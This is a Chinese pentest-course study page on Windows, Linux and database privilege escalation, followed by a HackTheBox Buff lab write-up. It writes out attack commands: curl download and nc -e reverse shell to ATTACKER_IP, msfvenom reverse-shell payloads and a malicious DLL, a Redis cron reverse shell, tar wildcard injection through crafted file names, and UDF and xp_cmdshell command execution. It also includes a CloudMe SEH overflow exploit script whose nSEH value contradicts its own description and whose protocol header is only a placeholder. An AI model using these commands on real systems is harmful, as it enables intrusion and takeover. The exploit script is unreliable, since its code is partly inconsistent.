---
title: XD安全渗透测试课程提权阶段学习笔记 Day58-64
description: 系统梳理XD安全渗透测试课程提权阶段（Day58-64）核心技术：Windows/Linux提权、数据库提权（MySQL/MSSQL/Oracle/Redis/PostgreSQL）、令牌窃取、烂土豆、DLL劫持、定时任务、内核漏洞（脏牛）、SUID、环境变量劫持、服务权限配置不当等实战技术体系，补充
  CloudMe 1.11.2 缓冲区溢出漏洞（Exploit-DB 44470）在 Windows 提权中的实战利用链：本地服务发现、端口转发访问、msfvenom
  生成载荷、获取 SYSTEM 权限的完整复现步骤。
category: program-analysis
tags:
- XD安全
- 渗透测试
- 提权
- Windows提权
- Linux提权
- 数据库提权
- 令牌窃取
- 烂土豆
- DLL劫持
- 定时任务
- 内核漏洞
- 脏牛
- CVE-2016-5195
- Dirty COW
- Kubernetes
- 容器逃逸
- SUID
- 服务权限
- CloudMe
- 缓冲区溢出
- Exploit-DB-44470
- chisel
- 端口转发
- msfvenom
- 学习笔记
date: '2024-01-15'
updated: '2026-11-18'
---
# XD安全渗透测试课程提权阶段学习笔记 Day58-64

> 原文来源：XD安全渗透测试课程微信归档文章，作者耳鼠整理；补充 HackTheBox Buff 靶机实战复现（CloudMe 1.11.2 缓冲区溢出提权链）

本页面系统整理 XD安全渗透测试课程第 58-64 天提权阶段学习内容，涵盖 Web 权限提升、Windows 本地提权、数据库提权、Linux 提权等核心技术模块，形成结构化知识清单并交叉引用现有技术详解页面。重点补充 **CloudMe 1.11.2 缓冲区溢出漏洞（Exploit-DB 44470）在 HackTheBox Buff 靶机中的完整实战利用链**：从 Gym Management Software 1.0 RCE 获取初始立足点、winPEAS 信息收集发现本地 CloudMe 服务、chisel 端口转发穿透 127.0.0.1:8888 限制、msfvenom 生成载荷、Exploit-DB 44470 漏洞利用获取 SYSTEM 权限的完整复现步骤。

---

## 权限提升整体框架

### 权限层级与获取途径

| 权限类型 | 获取方式 | 可操作范围 |
|---------|---------|-----------|
| 后台权限 | 爆破、注入猜解、弱口令 | 操作应用界面内容、数据图片；若存在文件操作功能可操作文件数据 |
| 网站权限 | 上述三种思路 | 查看/修改程序源代码、读取配置文件（接口配置、数据库配置）、收集服务器 OS 信息 |
| 数据库权限 | 配置文件泄露、Webshell 读取配置 | 数据库增删改查 |
| 接口权限 | 后台修改配置、网站权限读取配置 | 邮件、短信、支付等第三方接口调用 |
| 系统权限 | 溢出漏洞、提权漏洞利用 | 服务器完全控制 |
| 域控权限 | 域渗透横向移动 | 整个域环境控制 |
| 容器/集群权限 | 容器逃逸、凭据窃取、K8s API 滥用 | 宿主机控制、集群资源枚举、横向移动至其他 Pod/Node |

> 关联页面：[[xd-security-pentest-course-curriculum]] 课程大纲导航 | [[xd-security-internal-network-penetration-notes-day65-66]] 域环境信息收集与横向移动 | [[kubernetes-penetration-testing]] Kubernetes 集群渗透测试全流程

---

## Day58：网站权限后台漏洞第三方获取

### 核心知识点
- 权限提升在渗透流程中的定位：前期-中期-后期知识关联
- 权限划分理解：当前权限对应可操作事项
- 利用成功后的思路总结：相关操作被拒绝时涉及提权

### 实战案例

#### 某挂机程序后台权限提升
- **后台地址发现** → 抓包分析 → 发现任意文件上传（无过滤）
- 关键功能点挖掘：SQL执行、文件操作（读取/写入）

#### 某BC广告导航页权限提升
- 中间件识别：phpStudy
- 利用 phpStudy 历史漏洞（Postman 构造恶意请求）

#### 苏丹大西瓜 GlassFish 中间件
- Fofa 资产收集 → 针对性漏洞利用

> 关联页面：[[xd-security-vulnerability-discovery-notes-day42-45]] 漏洞发现工具链 | [[xd-security-waf-bypass-techniques-day46-49]] WAF绕过策略

---

## Day59：Windows 溢出漏洞及 AT/SC/PS 提权

### 基础知识储备
- 用户及用户组权限划分
- Windows 提权核心命令
- 系统版本对应漏洞适配性

### 提权工具对比

| 工具 | 运行环境 | 适用场景 | 特点 |
|------|---------|---------|------|
| Vulmap | PowerShell | 本地提权 | 对 Web 提权不友好 |
| Wesng | - | Web 提权 | 主要用于 Web 环境 |
| WindowsVulnScan | PowerShell | 本地/Web | 可导入 systeminfo 信息离线扫描 |

> 关联页面：[[metasploit-framework-basics-tutorial]] Metasploit 基础使用 | [[peda-buffer-overflow-analysis-guide]] 缓冲区溢出分析指南

### 实战案例

#### 基于 Web 环境提权（阿里云靶机）
1. 已获 Web 权限 → 信息收集补丁情况
2. 补丁筛选 → MSF 或特定 EXP 利用
3. MSF 生成木马 → Webshell 上传执行 → 反弹 Shell
4. 阿里云安全组开放端口或隧道技术绕过

#### 基于本地环境提权 - 系统溢出漏洞
- CVE-2020-0787 Windows 本地提权

#### AT/SC/PS 命令提权（Windows 2003/2008/7）

**at 计划任务**
```cmd
at 15:13 /interactive cmd.exe
```
- 适用 Win7 之前系统，到时自动执行 SYSTEM 权限 cmd

**sc 服务创建**
```cmd
sc create syscmd binpath= "cmd /k start" type= own type= interact
sc start syscmd
```
- 据称可针对 Win7/Win8

**PsExec (PSTools)**
```cmd
psexec.exe -accepteula -s -i -d notepad.exe
```
- 针对 Windows 2008，需下载 PSTools
- 以 SYSTEM 权限启动进程

### 思路总结
1. 提权方法有环境适用性差异，也有通用方法
2. 操作系统版本决定利用面
3. 部分需特定环境（数据库、第三方软件）

---

## Day60：MySQL/MSSQL/Oracle 数据库提权

### 核心前提
- 获得数据库账号密码（Web/本地均可尝试）
- 服务器开启数据库服务
- 拥有最高权限用户密码
- 除 Access 外，其他数据库均有提权可能

### 提权通用流程
1. **探针**：端口、服务、其他方式判断数据库服务
2. **收集**：配置文件、存储文件、暴力破解获取最高权限密码
3. **分类利用**：按数据库类型选择对应技术

### MySQL 提权演示

#### UDF 提权
- **前提**：读取网站数据库配置文件（命名规则：sql/data/inc/config/conn/database/common/include 等）
- **密码获取**：MySQL 密码存储于 mysql 库 user.MYD 文件
  - 路径：`@@basedir/data/数据库名/表名.myd`
- **外联判断**：脚本暴力猜解（本地连接本地 vs 远程工具爆破）
- **版本差异**：
  - MySQL < 5.1：导出至 `C:/Windows` 或 `system32`
  - MySQL >= 5.1：导出至安装目录 `/lib/plugin/`（需手工创建或 NTFS 流创建）
- **实操**：`select 'x' into dumpfile '目录/lib/plugin::INDEX_ALLOCATION';` 创建目录 → 导出 DLL → `create function` 注册 → 命令执行

#### MOF 提权
- 导出自定义 MOF 文件到系统目录加载
- 参考：cnblogs.com/xishaonian/p/6384535.html

#### 启动项提权
- 导出可执行文件到启动目录，配合重启执行
- 实验环境：Win2012 + MSF `exploit/mysql/mysql_start_up`

#### 反弹 Shell 提权
- 利用 `select ... into outfile` 写入反弹命令

> 关联页面：[[mysql-dnslog-injection-loadfile-unc]] MySQL load_file DNSLog 外带 | [[xd-security-file-inclusion-notes]] 文件包含配置文件读取

### MSSQL 提权演示

#### xp_cmdshell
```sql
-- 启用
EXEC sp_configure 'show advanced options',1; RECONFIGURE;
EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE;
-- 执行
EXEC master.dbo.xp_cmdshell '命令';
```
- MSSQL 2000 默认开启，2005+ 默认关闭
- 若被删除可上传 `xplog70.dll` 恢复

#### sp_oacreate/sp_oamethod
```sql
DECLARE @shell INT;
EXEC sp_oacreate 'wscript.shell', @shell OUTPUT;
EXEC sp_oamethod @shell, 'run', NULL, 'cmd.exe /c whoami > c:\\1.txt';
```
- 调用 OLE 对象执行系统命令

#### 沙盒模式 / 映像劫持
- 相关注册表配置利用

> 关联页面: [[xd-security-code-audit-notes-day50-57]] 代码审计中数据库配置泄露挖掘

### Oracle 提权演示 (Oracleshell 工具)

| 模式 | 前提 | 效果 |
|------|------|------|
| 普通用户 | 普通连接账号 | 提权至 DBA，以 Oracle 实例权限执行命令 |
| DBA用户 | 拥有 DBA 账号 | 一键执行测试，省去创建存储过程步骤 |
| 注入模式 | 存在 Oracle 注入点 | 通过注入点直接执行系统命令（无回显，需自行验证） |

---

## Day61：Redis/PostgreSQL & 令牌窃取 & 进程注入

### Redis 提权
**前提**：配置不当（未授权访问/弱口令）、以 root 运行

| 方法 | 说明 |
|------|------|
| 计划任务反弹 Shell | `config set dir /var/spool/cron/` → `config set dbfilename root` → 写入反弹命令 |
| SSH 公钥写入 | `config set dir /root/.ssh/` → `config set dbfilename authorized_keys` → 写入公钥 |
| 低权限写 Webshell | `config set dir /var/www/html/` → `config set dbfilename shell.php` → 写入 Webshell |

**修复**：绑定 IP、设置密码、低权限运行、禁用登录

### PostgreSQL 提权
- **CVE-2019-9193** / **CVE-2018-1058**
- 9.3-11 版本，管理员或拥有 `COPY TO/FROM PROGRAM` 权限的用户可执行任意命令
- 修复：升级版本或打补丁

### Windows 令牌窃取提权 (Win2008/7)

**原理**：进程由用户执行，可窃取该用户令牌；远程过程调用时请求提升权限生成特权令牌

**实战流程 (MSF)**：
1. `getsystem` 尝试提权失败
2. `load incognito` 加载模块
3. `list_tokens -u` 列举可用令牌
4. `impersonate_token "NT AUTHORITY\\SYSTEM"` 窃取 SYSTEM 令牌
5. 成功后生成木马反弹 Shell

### Windows 进程注入提权 (Win2003/10)
- 利用注入进程所有者实现权限共享
- 主要适用 Win2008 之前系统
- 工具：`pexec64` (针对 32/64 位进程注入)
- 监听端口等待连接反弹 cmd

> 关联页面：[[cobalt-strike-external-c2-smb-beacon]] 进程注入与 SMB Beacon 通信 | [[phantom-dll-hollowing-technique]] Phantom DLL Hollowing 技术

---

## Day62：烂土豆 & DLL 劫持 & 引号路径 & 服务权限

### 必备知识点关联

| 技术 | 适用权限 | 核心原理 |
|------|---------|---------|
| 令牌窃取+烂土豆 | Web/数据库权限 | 非服务类用户无法直接窃取，烂土豆伪造 SYSTEM 令牌 |
| 不带引号服务路径 | Web/本地 | 空格路径解析漏洞，植入同名可执行文件 |
| 不安全服务权限 | 本地 (Web几率小) | 普通用户对服务有写权限，可修改二进制路径 |
| DLL 劫持 | 需第三方软件控制权 | 应用启动搜索 DLL 顺序劫持 |
| AlwaysInstallElevated | 极少 | 默认禁用，利用机会少 |

### 实战案例

#### Win2012 烂土豆 + 令牌窃取 (Web 权限)
```cmd
# Webshell 上传 potato.exe 到 C:\Users\Public
# MSF 控制台操作
use incognito
list_tokens -u
execute -cH -f ./potato.exe
list_tokens -u
impersonate_token "NT AUTHORITY\\SYSTEM"
```
- 烂土豆执行后生成 SYSTEM 令牌，再窃取成功

#### Win2012 DLL 劫持 + MSF (Web 权限)
1. **信息收集**：发现 FlashFXP 等第三方软件
2. **进程调试**：火绒剑分析启动加载的非系统 DLL
3. **生成恶意 DLL**：
   ```bash
   msfvenom -p windows/meterpreter/reverse_tcp lhost=IP lport=PORT -f dll > xiaodi.dll
   ```
4. **替换 DLL** → MSF 监听 → 管理员运行软件触发 → 反弹会话 → 令牌窃取提权至 SYSTEM

**条件**：有第三方软件、能替换 DLL、管理员会运行该程序

#### Win2012 不安全服务权限 (本地权限)
- `accesschk.exe /accepteula -uwcqv "Authenticated Users" *` 查找可写服务
- `sc qc 服务名` 查看当前配置
- `sc config 服务名 binpath= "cmd.exe /c ..."` 修改二进制路径
- 重启服务或 `sc start` 获取 SYSTEM 会话

#### Win2012 不带引号服务路径 (Web/本地)
```cmd
wmic service get name,displayname,pathname,startmode | findstr /i "auto" | findstr /i /v "c:\windows\\" | findstr /i /v """
```
- 发现路径含空格且无引号的服务
- 在空格前目录放置同名可执行文件 (如 `C:\Program.exe`)
- 服务启动时执行植入文件

### Windows 提权知识体系总结
- **权限层**：用户组划分、令牌机制
- **系统层**：版本对应漏洞、补丁筛选
- **防护层**：AV/EDR 绕过、免杀技术、文件落地 vs 无文件

> 关联页面：[[xd-security-python-security-development-notes]] PHP异或免杀Webshell生成 | [[xd-security-awd-competition-strategies]] AWD赛制加固与利用并行

---

## Day63：Linux 脏牛内核漏洞 & SUID & 信息收集

### 自动化信息收集脚本

| 脚本 | 语言 | 特点 |
|------|------|------|
| LinEnum | Shell | 经典枚举，上传至 `/tmp` 赋权执行 |
| Linuxprivchecker | Python | 需目标有 Python 环境 |
| linux-exploit-suggester | Shell | 内核漏洞匹配 |
| linux-exploit-suggester-2 | Perl | 另一种内核漏洞匹配工具 |

**用途**：信息收集为后续提权做准备；漏洞探针判定可能存在的漏洞

### Linux SUID 提权演示 (阿里云 Web 权限)

**漏洞成因**：`chmod u+s` 赋予 SUID 位，用户执行程序时以 root 权限运行

**检测命令**：
```bash
find / -user root -perm -4000 -print 2>/dev/null
find / -perm -u=s -type f 2>/dev/null
find / -user root -perm -4000 -exec ls -ldb {} \;
```

**实战利用 (find 命令 SUID)**：
```bash
touch xiaodi
find xiaodi -exec whoami \;
find xiaodi -exec netcat -lvp 5555 -e /bin/sh \;
# 攻击机连接反弹 Shell
```

**流程**：冰蝎连接 Webshell → MSF 监听配合冰蝎反弹 Meterpreter → 上传枚举脚本 → 发现 `find` 有 SUID → 利用获取 root

### Linux 内核漏洞提权演示 (墨者靶机 Ubuntu 16.04)

**CVE-2017-16995**
1. 连接目标 → 上传检测脚本获取可利用漏洞
2. 选择 CVE-2017-16995 → 下载 EXP 源码
3. 上传目标 → `gcc 45010.c -o 45010` 编译
4. `chmod +x 45010 && ./45010` 执行提权

### Linux 脏牛漏洞演示 (VulnHub 靶机)

**完整攻击链**：
1. `nmap` 发现存活主机 → 端口扫描
2. 识别 CMS (Drupal) → MSF 搜索对应模块
3. 利用 Drupal 漏洞获取 Webshell
4. 运行 `linux-exploit-suggester` 发现 **CVE-2016-5195 (Dirty COW)**
5. 下载 EXP → 上传 → 编译 → 执行 → 获取 root

> 关联页面：[[vulnhub-doubletrouble-writeup]] Shellshock + Dirty COW 完整复现 | [[vulnhub-sar-writeup]] Cron + CVE-2021-3493 提权 | [[xd-security-incident-response-notes]] 应急响应日志分析溯源

---

## 🎯 重点补充：CloudMe 1.11.2 缓冲区溢出漏洞（Exploit-DB 44470）Windows 提权实战复现

> 来源：HackTheBox Buff 靶机实战记录（微信归档文章）

### 场景背景
- **靶机**：HackTheBox Buff (10.10.10.128)
- **初始入口**：Gym Management Software 1.0 RCE (未授权远程代码执行)
- **初始权限**：Web 应用用户 (低权限)
- **目标**：利用本地运行的 CloudMe 1.11.2 服务 (127.0.0.1:8888) 缓冲区溢出漏洞提权至 SYSTEM

### 完整利用链路

#### 1️⃣ 初始立足点：Gym Management Software 1.0 RCE
```bash
# 端口扫描发现开放端口
ports=$(nmap -p- --min-rate=1000 -T4 10.10.10.128 | grep ^[0-9] | cut -d '/' -f 1 | tr '\n' ',' | sed s/,$//)
nmap -sC -sV -p$ports 10.10.10.128
```
- 发现 7680、8080 端口开放
- 8080 端口运行 Gym Management Software 1.0
- 搜索公开 Exploit 并成功利用获取 Webshell

#### 2️⃣ 交互式 Shell 升级
```bash
# 攻击机搭建 HTTP 服务托管 nc.exe
python -m http.server 80

# 靶机下载 nc.exe (需支持 -e 参数的 Windows 版本)
curl http://ATTACKER_IP/nc.exe -o nc.exe

# 反弹 cmd shell
nc.exe -e cmd.exe ATTACKER_IP 4444
```
- 使用支持 `-e` 参数的 `nc.exe` (参考链接：github.com/int0x33/nc.exe)

#### 3️⃣ 信息收集与本地服务发现
```cmd
# 上传 winPEAS 进行本地枚举
# 发现关键信息：CloudMe 进程监听 127.0.0.1:8888
netstat -ano
```
**winPEAS 关键发现**：
- CloudMe 1.11.2 进程以用户权限运行
- 监听 `127.0.0.1:8888` (仅本地回环地址)
- 对应 Exploit-DB 44470 缓冲区溢出漏洞

#### 4️⃣ 端口转发穿透本地限制 (chisel TCP 隧道)
**核心问题**：CloudMe 仅绑定 127.0.0.1，无法从外部直接访问

**解决方案**：使用 chisel 建立 TCP 隧道，将攻击机端口转发至靶机本地 8888 端口

```bash
# 攻击机运行 chisel Server
./chisel server --reverse -p 9999

# 靶机运行 chisel Client (上传 chisel.exe 后执行)
./chisel client ATTACKER_IP:9999 R:8888:127.0.0.1:8888
```
- **原理**：靶机 Client 连接攻击机 Server 的 9999 端口，并在攻击机上开启监听 8888 端口，所有发往攻击机 8888 的流量经隧道转发至靶机 127.0.0.1:8888
- **验证**：攻击机本地 `nc -zv 127.0.0.1 8888` 连通即成功

> 关联页面：[[port-forwarding-penetration-testing]] 端口转发实战详解 (含 chisel、frp、netsh 多技术对比) | [[frp内网渗透应用]] frp 多级隧道实战 | [[xd-security-internal-network-penetration-notes-day71-72]] ICMP/DNS隧道与端口转发对比

#### 5️⃣ 漏洞利用载荷生成 (msfvenom)
```bash
# 生成针对 CloudMe 1.11.2 的缓冲区溢出载荷
# Exploit-DB 44470 针对 CloudMe 1.11.2 的 SEH 覆盖型缓冲区溢出
msfvenom -p windows/shell_reverse_tcp LHOST=ATTACKER_IP LPORT=4445 -f python -b '\x00\x0a\x0d' -v payload
```
- **关键点**：
  - 坏字符过滤：`\x00\x0a\x0d` (空字节、换行、回车)
  - 载荷类型：`windows/shell_reverse_tcp` (反弹原始 cmd shell)
  - 编码器自动处理坏字符 (默认 shikata_ga_nai)
- **输出**：Python 格式的 shellcode 变量 `payload = b"..."`

#### 6️⃣ Exploit-DB 44470 漏洞利用脚本构造
**漏洞原理**：CloudMe 1.11.2 处理特定协议消息时存在栈缓冲区溢出，可覆盖 SEH 链实现代码执行

**利用脚本关键结构** (Python)：
```python
#!/usr/bin/env python
import socket, struct

# 目标：攻击机本地 8888 (经 chisel 隧道转发至靶机 127.0.0.1:8888)
target_ip = "127.0.0.1"
target_port = 8888

# msfvenom 生成的 shellcode
payload = b"..."  # 此处填入 msfvenom 输出的字节码

# 偏移量与 SEH 覆盖构造 (Exploit-DB 44470 固定偏移)
# 缓冲区大小 1052 字节，SEH 偏移 1036
buffer = b"A" * 1036           # 填充至 SEH
buffer += struct.pack("<L", 0x61616161)  # nSEH (短跳转)
buffer += struct.pack("<L", 0x1001F0B9)  # SEH: ppr (pop pop ret) in CloudMe binary
buffer += b"\x90" * 20         # NOP sled
buffer += payload              # shellcode
buffer += b"D" * (1500 - len(buffer))  # 补齐

# 协议头构造 (CloudMe 专有协议)
packet = b"\x00\x00\x00\x90" + buffer  # 示例头部，实际需按协议规范

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.connect((target_ip, target_port))
s.send(packet)
s.close()
```
- **关键地址**：`0x1001F0B9` 为 CloudMe 模块内 `pop pop ret` gadget 地址 (ASLR 未启用模块)
- **nSEH**：短跳转指令 (如 `\xEB\x06\x90\x90`) 跳过 SEH 指向 shellcode

#### 7️⃣ 执行利用获取 SYSTEM 权限
```bash
# 攻击机监听反弹端口
nc -lvp 4445

# 运行利用脚本 (针对攻击机本地 8888，实则打靶机 CloudMe)
python exploit_44470.py
```
- 成功触发缓冲区溢出 → 覆盖 SEH → 执行 shellcode → 反弹 SYSTEM 权限 cmd shell
- 验证：`whoami` 输出 `nt authority\system`

#### 8️⃣ 旗标获取
```cmd
type C:\Users\Administrator\Desktop\root.txt
```

### 利用链总结图解

```mermaid
graph LR
    A[Gym Management 1.0 RCE] --> B[Webshell]
    B --> C[nc.exe 反弹 cmd shell]
    C --> D[winPEAS 枚举]
    D --> E[发现 CloudMe 127.0.0.1:8888]
    E --> F[chisel 反向 TCP 隧道]
    F --> G[攻击机 8888 -> 靶机 127.0.0.1:8888]
    G --> H[msfvenom 生成 shellcode]
    H --> I[Exploit-DB 44470 SEH 溢出利用]
    I --> J[反弹 SYSTEM shell]
    J --> K[读取 root.txt]
```

### 关键技术点速查表

| 环节 | 工具/技术 | 关键参数/要点 |
|------|----------|-------------|
| 初始漏洞 | Gym Management Software 1.0 RCE | 公开 Exploit、未授权 |
| Shell 升级 | nc.exe (支持 -e) | github.com/int0x33/nc.exe |
| 本地枚举 | winPEAS | 进程、服务、补丁、计划任务 |
| 目标服务 | CloudMe 1.11.2 | 127.0.0.1:8888、Exploit-DB 44470 |
| 端口转发 | chisel (反向模式) | `server --reverse -p 9999` / `client IP:9999 R:8888:127.0.0.1:8888` |
| 载荷生成 | msfvenom | `-p windows/shell_reverse_tcp -b '\x00\x0a\x0d' -f python` |
| 漏洞利用 | SEH 覆盖缓冲区溢出 | 偏移 1036、ppr 0x1001F0B9、nSEH 短跳 |
| 最终权限 | SYSTEM | `nt authority\system` |

### 防御与检测视角

| 防御层面 | 措施 |
|---------|------|
| 应用层 | 升级 CloudMe 至修复版本 (>= 1.11.3)；禁用不必要的本地服务 |
| 网络层 | 限制本地回环服务暴露；监控异常端口转发行为 (chisel/frp/ngrok 特征流量) |
| 主机层 | 启用 DEP/ASLR/CFG；部署 EDR 监控 SEH 覆盖、异常进程创建 (lsass.exe 注入等) |
| 审计层 | 记录进程命令行、网络连接 (Sysmon Event ID 1/3/8)；关联 winPEAS/chisel 等工具特征 |

> 关联页面：[[hackthebox-buff-writeup]] HackTheBox Buff 完整复现 | [[metasploit-framework-basics-tutorial]] msfvenom 载荷生成详解 | [[port-forwarding-penetration-testing]] 端口转发技术体系 (chisel/frp/netsh/SSH隧道) | [[xd-security-internal-network-penetration-notes-day71-72]] 隧道技术实战 (ICMP/DNS/端口转发/Netcat)

---

## Day64：Linux 定时任务 & 环境变量 & 数据库提权

### 环境变量劫持提权 (本地用户 + SUID)

**原理**：`PATH` 环境变量优先级，伪造系统命令

**条件**：
1. 目标二进制有 SUID 权限
2. 需本地用户交互环境 (Webshell 无法直接 `export PATH` 生效)

**演示**：
```c
// demo.c
int main() { setuid(0); system("/bin/sh"); }
```
```bash
gcc demo.c -o shell
cp /bin/sh /tmp/ps
export PATH=/tmp:$PATH
./shell  # 执行 /tmp/ps (实际是 /bin/sh) 获取 root
```

### 定时任务提权 (三种场景)

#### 相对路径问题 (实验未成功)
- `/etc/crontab` 中脚本使用相对路径
- 计划任务默认在特定目录执行
- 攻击者在用户目录创建同名恶意脚本

#### 通配符命令注入 (本地提权经典)
**不安全备份命令**：`cd /home/undead/script; tar czf /tmp/backup.tar.gz *`

**利用**：
```bash
echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' > /home/undead/script/test.sh
echo "" > "--checkpoint-action=exec=sh test.sh"
echo "" > "--checkpoint=1"
```
- `tar` 通配符 `*` 会将文件名作为参数传递
- `--checkpoint-action=exec` 执行指定脚本
- 生成 `/tmp/bash` 带 SUID → 执行获取 root

**扩展**：其他支持参数执行的命令同理可利用

#### 权限配置不当
- 定时任务脚本权限 `777/775` 允许普通用户修改
- 直接覆盖脚本内容植入提权命令
- 判断：`ls -al 定时任务目录`

### Linux MySQL UDF 提权 (VulnHub 靶机)

**完整流程**：
1. `nmap` 发现目标 → 目录遍历发现 `PHPMailerAutoload.php`
2. 利用 PHPMailer 漏洞 (CVE-2016-10033/10045) 反弹 Shell
3. 冰蝎连接 → 上传枚举脚本 → 发现 MySQL root 密码 (配置文件)
4. `searchsploit` 搜索 MySQL UDF 提权 (EDB-ID 1518 `raptor_udf.c`)
5. 本地编译 `.so` 动态库 (目标可能无 gcc)：
   ```bash
   gcc -g -c raptor_udf.c
   gcc -g -shared -o raptor_udf.so raptor_udf.o
   ```
6. 上传 `.so` → MySQL 导出 UDF：
   ```sql
   USE mysql;
   CREATE TABLE foo(line BLOB);
   INSERT INTO foo VALUES(LOAD_FILE('/tmp/1518.so'));
   SELECT * FROM foo INTO DUMPFILE '/usr/lib/mysql/plugin/1518.so';
   CREATE FUNCTION do_system RETURNS INTEGER SONAME '1518.so';
   SELECT do_system('cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash');
   ```
7. 执行 `/tmp/rootbash -p` 获取 root

> 关联页面：[[xd-security-src-vulnerability-hunting-notes-day86-88]] FOFA 语法与 JS 指纹识别 | [[proftpd-133c-backdoor-exploitation]] ProFTPd 后门利用链

---

## Linux 提权漏洞查找扩展总结

1. **提权环境与信息收集**：SUID、定时任务、潜在漏洞、第三方服务应用
2. **最新漏洞关注点**：二次开发枚举脚本、自动化检测能力建设
3. **搜索渠道**：本地 `searchsploit`、远程 Exploit-DB 站点
4. **其他提权手法**：
   - 密码复用 (MySQL/第三方应用密码可能同 root)
   - GUID/SGID 程序利用
   - `sudo` 配置错误 (`sudo -l` 检查)
   - 內核漏洞 (脏牛、CVE-2017-16995 等)
   - 容器逃逸 (Docker 环境、Kubernetes 特权容器/HostPath/凭据窃取)

> 关联页面：[[xd-security-internal-network-penetration-notes-day67-68]] 域横向移动凭证复用 | [[xd-security-internal-network-penetration-notes-day69-70]] Cobalt Strike 内网漫游 | [[frp内网渗透应用]] frp 多级隧道实战 | [[kubernetes-penetration-testing]] Kubernetes 集群渗透测试全流程

---

## 交叉引用导航

| 阶段 | 关联页面 | 核心内容 |
|------|---------|---------|
| 课程总览 | [[xd-security-pentest-course-curriculum]] | 88天课程大纲、网盘资源 |
| 基础阶段 | [[xd-security-pentest-basic-stage-notes]] | Web基础、SQL注入、文件上传 |
| 代码审计 | [[xd-security-code-audit-notes-day50-57]] | PHP/Java审计、CMS实战、框架漏洞 |
| 漏洞发现 | [[xd-security-vulnerability-discovery-notes-day42-45]] | 扫描器实战、移动/API安全 |
| WAF绕过 | [[xd-security-waf-bypass-techniques-day46-49]] | 三大WAF绕过、Payload变异 |
| 逻辑漏洞 | [[xd-security-logic-vulnerability-notes-day33-36]] | 越权、支付篡改、验证绕过 |
| XSS | [[xd-security-xss-vulnerability-notes-day25-28]] | 分类、BeEF、WAF绕过、XSStrike |
| CSRF/SSRF/RCE | [[xd-security-csrf-ssrf-rce-notes-day29-30]] | Pikachu实战、Webmin/Struts2/HFS |
| 反序列化/XXE | [[xd-security-deserialization-xxe-notes-day37-39]] | PHP/Java反序列化、Blind XXE、UTF-16BE |
| 文件包含 | [[xd-security-file-inclusion-notes]] | LFI/RFI、伪协议、敏感路径 |
| 内网渗透 Day65-66 | [[xd-security-internal-network-penetration-notes-day65-66]] | 域环境判断、四维信息收集、at/schtasks/impacket |
| 内网渗透 Day67-68 | [[xd-security-internal-network-penetration-notes-day67-68]] | SMB/WMI/Pass-the-Hash/Key/Ticket、黄金票据 |
| 内网渗透 Day69-70 | [[xd-security-internal-network-penetration-notes-day69-70]] | Cobalt Strike、Kerberoasting、SOCKS代理、frp/ngrok |
| 隧道/会话移交 | [[xd-security-internal-network-penetration-notes-day71-72]] | ICMP/DNS隧道、CS↔MSF会话移交、Webshell溯源 |
| 应急响应 | [[xd-security-incident-response-notes]] | 日志分析、勒索病毒、自动化工具箱 |
| Python安全开发 | [[xd-security-python-security-development-notes]] | 信息收集自动化、SqlmapAPI、Pocsuite3、免杀 |
| SRC漏洞挖掘 | [[xd-security-src-vulnerability-hunting-notes-day86-88]] | 教育SRC、CNVD、.NET单点登录、MSSQL写Shell |
| CTF实战 | [[xd-security-ctf-flag-notes-day83-85]] | 序列化、SSTI、PHP弱类型、Java WEB-INF/XXE |
| AWD攻防 | [[xd-security-awd-competition-strategies]] | 赛制规则、不死马、inotify、微型WAF、蜜罐 |
| 蓝队防御 | [[xd-security-blue-team-defense]] | ATT&CK映射、HFish蜜罐、NIDS/HIDS、检测规则 |
| Kubernetes 渗透 | [[kubernetes-penetration-testing]] | 文件上传、Dirty COW 提权、凭据窃取、kubectl 集群探索、Master 节点负载限制 |
| VulnHub 实战 | [[vulnhub-doubletrouble-writeup]] | Shellshock + Dirty COW 完整攻击链复现 |
| 内核硬化 | [[linux-kernel-hardening-mechanisms]] | Linux 内核编译期/运行期缓解措施、Grsecurity/PaX 特性 |
| 端口转发实战 | [[port-forwarding-penetration-testing]] | chisel/frp/netsh/SSH隧道、CloudMe 127.0.0.1:8888 穿透案例 |
| HackTheBox Buff | [[hackthebox-buff-writeup]] | Gym Management RCE → winPEAS → CloudMe 44470 → SYSTEM 完整链路 |

---

## 结语

本页面梳理了 XD安全渗透测试课程 Day58-64 提权阶段的核心技术体系，覆盖 **Windows 本地/Web 提权**、**数据库提权 (MySQL/MSSQL/Oracle/Redis/PostgreSQL)**、**Linux 提权 (SUID/内核漏洞/定时任务/环境变量/UDF)** 等实战场景。重点补充了 **HackTheBox Buff 靶机中 CloudMe 1.11.2 缓冲区溢出漏洞 (Exploit-DB 44470) 的完整实战利用链**：

1. **初始入口**：Gym Management Software 1.0 RCE → Webshell → nc.exe 反弹 cmd shell
2. **本地枚举**：winPEAS 发现 CloudMe 1.11.2 监听 127.0.0.1:8888
3. **端口转发**：chisel 反向 TCP 隧道穿透本地回环限制 (攻击机 8888 → 靶机 127.0.0.1:8888)
4. **载荷生成**：msfvenom 生成坏字符过滤后的 `windows/shell_reverse_tcp` shellcode
5. **漏洞利用**：Exploit-DB 44470 SEH 覆盖型缓冲区溢出 (偏移 1036、ppr 0x1001F0B9、nSEH 短跳)
6. **权限获取**：成功反弹 SYSTEM 权限 shell (`nt authority\system`)

每个技术点均给出原理、前提条件、利用流程、工具命令及修复建议，并通过交叉引用连接知识库现有技术详解页面，形成可检索、可复用的结构化知识资产。

> 技术交流，勿做违法用途。

## 来源

- [3072-201906-202301_17](../sources/3072-201906-202301_17.md)
